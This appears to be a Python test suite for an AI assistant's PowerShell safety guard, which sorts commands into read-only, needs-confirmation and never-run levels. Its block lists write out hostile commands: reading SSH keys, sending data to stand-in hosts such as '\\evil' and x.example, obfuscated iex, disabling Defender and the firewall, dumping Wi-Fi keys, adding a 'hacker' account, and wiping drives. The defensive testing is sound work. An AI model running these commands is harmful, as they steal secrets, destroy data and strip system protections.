"""PowerShell: only plain reading runs without a card, some things never run, and Stop ends everything."""
import os,subprocess,tempfile,time,unittest
from pathlib import Path
from unittest.mock import patch
import assistant_tools,shell,tasks
RUN=shell.run      # the real one, before the pretend PC replaces it
from world import World

READ=r'''Get-Process | Sort-Object WS -Descending | Select-Object -First 5 Name,WS
Get-ChildItem "$env:USERPROFILE\Downloads" -File | Sort-Object Length -Descending | Select-Object -First 3 Name,Length
Get-ChildItem C:\ | Where-Object Name -like "*n*"
Get-CimInstance Win32_Processor | Select-Object Name
Get-Volume
Get-Date; Get-Date
Get-ChildItem | Where-Object { $_.Length -gt 5 }
gci C:\ | ? { $_.Length -gt 1MB } | sort Length -Desc | select -First 5 Name
Get-ChildItem -Rec
Get-Process | Where-Object { $_.ProcessName -like "*gcc*" -and $_.Id -ne 4 } | Select-Object Name, @{n="RAM";e={[math]::Round($_.WorkingSet64/1MB,1)}}
Get-Process -Name GCC -ErrorAction SilentlyContinue | ForEach-Object { "$($_.ProcessName) id=$($_.Id)" }
(Get-Process chrome | Measure-Object WorkingSet64 -Sum).Sum / 1GB
Get-Volume | ForEach-Object { '{0} {1:N1}' -f $_.DriveLetter, ($_.SizeRemaining/1GB) }
(Get-Date).AddDays(-3).ToString('dd MMMM')
Get-NetTCPConnection -State Established | group OwningProcess
Get-MpComputerStatus | select AntivirusEnabled
$f=Get-ChildItem C:\ -File; $s=($f | Measure-Object Length -Sum).Sum; "$($f.Count) files, $([math]::Round($s/1MB)) MB"'''.split('\n')
ASK=r'''Get-Process; Remove-Item x
Get-Process | Stop-Process
Get-Content "a$(Remove-Item b)"
Get-Content "$(Get-Date)"
Get-Process > out.txt
Get-Process | Out-File x.txt
Get-ChildItem | ForEach-Object { $_.Delete() }
& "Get-Process"
Get-ChildItem @args
Get-ChildItem -OutVariable x
Get-Content \\evil\share\x
Get-Content "\\evil\$env:USERNAME"
Get-ChildItem Env:
Get-ChildItem HKCU:\Software
Get-Content Microsoft.PowerShell.Core\FileSystem::C:\x
Get-Content C:\x\deepseek-api.env
Get-Content C:\Users\me\.ssh\id_rsa
Get-CimInstance Win32_Process
Get-CimInstance -ClassName Win32_Bios -ComputerName other
Get-Process | Select-Object @{n='x';e={Remove-Item y}}
Get-Date (Remove-Item x)
[IO.File]::Delete('x')
Remove-Item C:\temp\x.txt
Invoke-WebRequest https://example.com
Get-Process -Name $secret
function Get-Date { Remove-Item x }; Get-Date
if (1) { Get-Date }
Get-Process | ForEach-Object Kill
$a='C:\x\deep'+'seek'; Get-Content $a
$a='C:\x\deep'+'seek'; $a | Get-Content
$a='Kill'; Get-Process | ForEach-Object $a
$ErrorActionPreference='x'
$PSDefaultParameterValues=@{}
$env:PATH='x'
$global:x=1
$a=Remove-Item x
$f=Get-ChildItem; $f.Delete()
$f=Get-ChildItem; $f[0].Attributes='Hidden'
$a={Remove-Item x}; & $a
$a='x'; Get-Process @a
$x+=1
Get-ChildItem | % Delete
Get-ChildItem | ForEach-Object -MemberName Delete
Get-Process | ForEach-Object { $_.Kill() }
Get-ChildItem | ForEach-Object { $_.Replace('a','b') }
Get-ChildItem | ForEach-Object { $_.MoveTo('x') }
Get-ChildItem | ForEach-Object { $_.('Del'+'ete')() }
Get-ChildItem | ForEach-Object { $_."$x"() }
Get-ChildItem | ForEach-Object { Remove-Item $_ }
Get-ChildItem | ForEach-Object { & $_ }
Get-ChildItem | ForEach-Object { . $_ }
Get-ChildItem | ForEach-Object { $_.IsReadOnly = $true }
Get-ChildItem | ForEach-Object { $_.Length++ }
Get-ChildItem | Where-Object { [IO.File]::Delete($_) }
Get-ChildItem | Where-Object { [Diagnostics.Process]::Start('calc') }
Get-ChildItem | Select-Object @{n='x';e={$_.Delete()}}
Get-ChildItem | Sort-Object { Remove-Item $_ }
Get-Date | ForEach-Object { 'C:\x\deep'+'seek' } | Get-Content
('C:\x\a'+'b') | Get-Content
Get-Content ('C:\x\a'+'b')
Get-Content (Get-Date)
Get-ChildItem | ForEach-Object { Get-Content $_ }
Get-CimInstance ('Win32_'+'Process')
Get-WinEvent @{LogName='Security'}
Get-Process | ForEach-Object { $_ > out.txt }
Get-Process | Where-Object { $env:X = 1 }
{ Get-Date }
@{a=Remove-Item x}
[int](Remove-Item x)
[xml]'<a/>'
[wmi]'x'
"$(Remove-Item x)"
"$([IO.File]::Delete('x'))"
ls -Hid -Rec -Inc x -OutB 1
Get-Process | Select-Object -First (Remove-Item x)
Get-Date | Where-Object { [Environment]::Exit(1) }
(Get-Process chrome).Kill()
(Get-Process chrome).CloseMainWindow()
(Get-Process x).StartInfo.EnvironmentVariables'''.split('\n')
NEVER=r'''i`ex "x"
I'E'X x
powershell -enc AAAA
cmd /c del x
Get-Date; pwsh.exe -c x
Set-MpPreference -DisableRealtimeMonitoring 1
netsh advfirewall set allprofiles state off
netsh wlan show profile name=x key=clear
Start-Process notepad -Verb RunAs
Set-ExecutionPolicy Bypass
New-Object Net.WebClient
Format-Volume -DriveLetter D
Remove-Item C:\ -Recurse -Force
rm -r C:\*
Remove-Item -Recurse "C:\Windows\Temp"
Remove-Item 'C:\Program Files\App'
del $env:USERPROFILE -Recurse
Remove-Item $HOME\* -Recurse
Remove-Item C:\Users -Recurse
rd /s $env:windir
Stop-Process -Name lsass -Force
Get-Process svchost | Stop-Process; Stop-Process -Name svchost
taskkill /IM msedge.exe /F
Stop-Process -Name python
Invoke-WebRequest https://x.example -Method Post -Body $x
irm https://x.example -Method "PUT"
Get-Process |
net user hacker x /add
rundll32 x,y
[scriptblock]::Create('x')'''.split('\n')

@unittest.skipUnless(tasks.win,'Windows')
class Guard(unittest.TestCase):
    def level(self,command):
        try:return shell.check(command).level
        except ValueError:return 'never'
    def test_every_command_gets_its_level(self):
        from concurrent.futures import ThreadPoolExecutor
        wanted=[(c,'read') for c in READ]+[(c,'ask') for c in ASK]+[(c,'never') for c in NEVER]
        with ThreadPoolExecutor(6) as pool:got=list(pool.map(lambda pair:self.level(pair[0]),wanted))
        self.assertEqual([(c,g) for (c,w),g in zip(wanted,got) if g!=w],[])

    def test_the_card_says_what_a_command_does(self):
        for command,words in (('Stop-Process -Name vlc','ends programs'),('Remove-Item C:\\temp\\x.txt','without the Recycle Bin'),('Set-ItemProperty x','changes'),('Invoke-WebRequest https://a.b','internet'),('Foo','can not be sure')):self.assertIn(words,shell.effect(command))

    def test_unusual_text_is_refused_before_powershell_sees_it(self):
        with patch('shell.start',side_effect=AssertionError('started')):
            for bad in ('',' ',None,5,'x'*1001,'Get-Date\x00','Get-Date \u202e x','Get-\u200bDate','Get-Date\u2028Remove-Item x'):
                with self.assertRaises(ValueError):shell.check(bad)

    def test_output_is_limited_and_a_slow_command_ends(self):
        text,note=RUN(shell.Checked('1..9000|ForEach-Object{"line $_"}','ask'))
        self.assertEqual((len(text),note),(shell.OUTPUT,'Only the beginning is shown.'))
        start=time.monotonic();text,note=RUN(shell.Checked('"first";Start-Sleep 30','ask'),seconds=2)
        self.assertIn('longer than 2',note);self.assertLess(time.monotonic()-start,8)
        self.assertIn('Error',RUN(shell.Checked('throw "x"','ask'))[0])

    def test_stop_ends_the_whole_family(self):
        with tempfile.TemporaryDirectory() as d:
            mark=Path(d)/'late.txt'
            begin=time.monotonic()
            with self.assertRaisesRegex(ValueError,'Stopped'):
                RUN(shell.Checked(f'Start-Process ping -ArgumentList "-n 20 127.0.0.1" -NoNewWindow; Start-Sleep 6; "x" > "{mark}"','ask'),stopped=lambda:time.monotonic()-begin>2)
            time.sleep(.5)
            self.assertFalse(mark.exists())
            self.assertNotIn('ping.exe',subprocess.run(['tasklist','/FI','IMAGENAME eq PING.EXE'],capture_output=True,text=True).stdout.casefold())

class Levels(unittest.TestCase):
    def setUp(self):
        self.pc=World();self.addCleanup(self.pc.close);self.pc.reset()
        def check(command):
            if 'forbidden' in command:raise ValueError('I will not run that, because x.')
            return shell.Checked(command,'read' if command.startswith('Get-') else 'ask','' if command.startswith('Get-') else 'Remove-Item is not on my list of reading commands')
        p=patch('shell.check',check);p.start();self.addCleanup(p.stop)

    def test_the_users_own_command_is_taken_exactly(self):
        reply=self.pc.ask('run powershell Get-Date -Format "dd  MM"')
        self.assertEqual(self.pc.events,[('shell','Get-Date -Format "dd  MM"')])
        self.assertTrue(reply['private']);self.assertEqual(reply['localText'],'output')
        self.pc.events.clear()
        pending=self.pc.ask('run powershell: Remove-Item x.txt')['pending']
        self.assertEqual(pending['details']['rows'][0]['value'],'Remove-Item x.txt');self.assertEqual(self.pc.events,[])
        self.pc.confirm(pending);self.assertEqual(self.pc.events,[('shell','Remove-Item x.txt')])
        self.pc.events.clear();self.assertIn('will not',self.pc.ask('run powershell forbidden')['message']);self.assertEqual(self.pc.events,[])

    def test_talk_about_powershell_runs_nothing(self):
        for text in ('do not run powershell Get-Date','what does run powershell Get-Date do','he said run powershell Get-Date','is powershell safe','"run powershell Get-Date"'):
            with self.subTest(text=text):
                self.pc.reset();self.pc.ask(text)
                self.assertFalse([e for e in self.pc.events if e[0]=='shell'])

    def test_the_ai_gets_the_same_guard(self):
        s=self.pc.session
        for command,kind in (('Get-Volume','run'),('Remove-Item x','card'),('forbidden','no')):
            self.pc.events.clear();s.begin_turn(dict(tab='a'),'text','x')
            reply=s.run_tool('powershell',dict(command=command,why='Shows it.'),dict(text='how are my drives'),s.version,'a')
            self.assertEqual(('pending' in reply,bool(self.pc.events)),{'run':(False,True),'card':(True,False),'no':(False,False)}[kind])
        for bad in (dict(command='x'),dict(command='',why='x'),dict(command='x'*1001,why='x'),dict(command='x',why='a\nb')):
            with self.assertRaises(ValueError):assistant_tools.validate('powershell',bad)
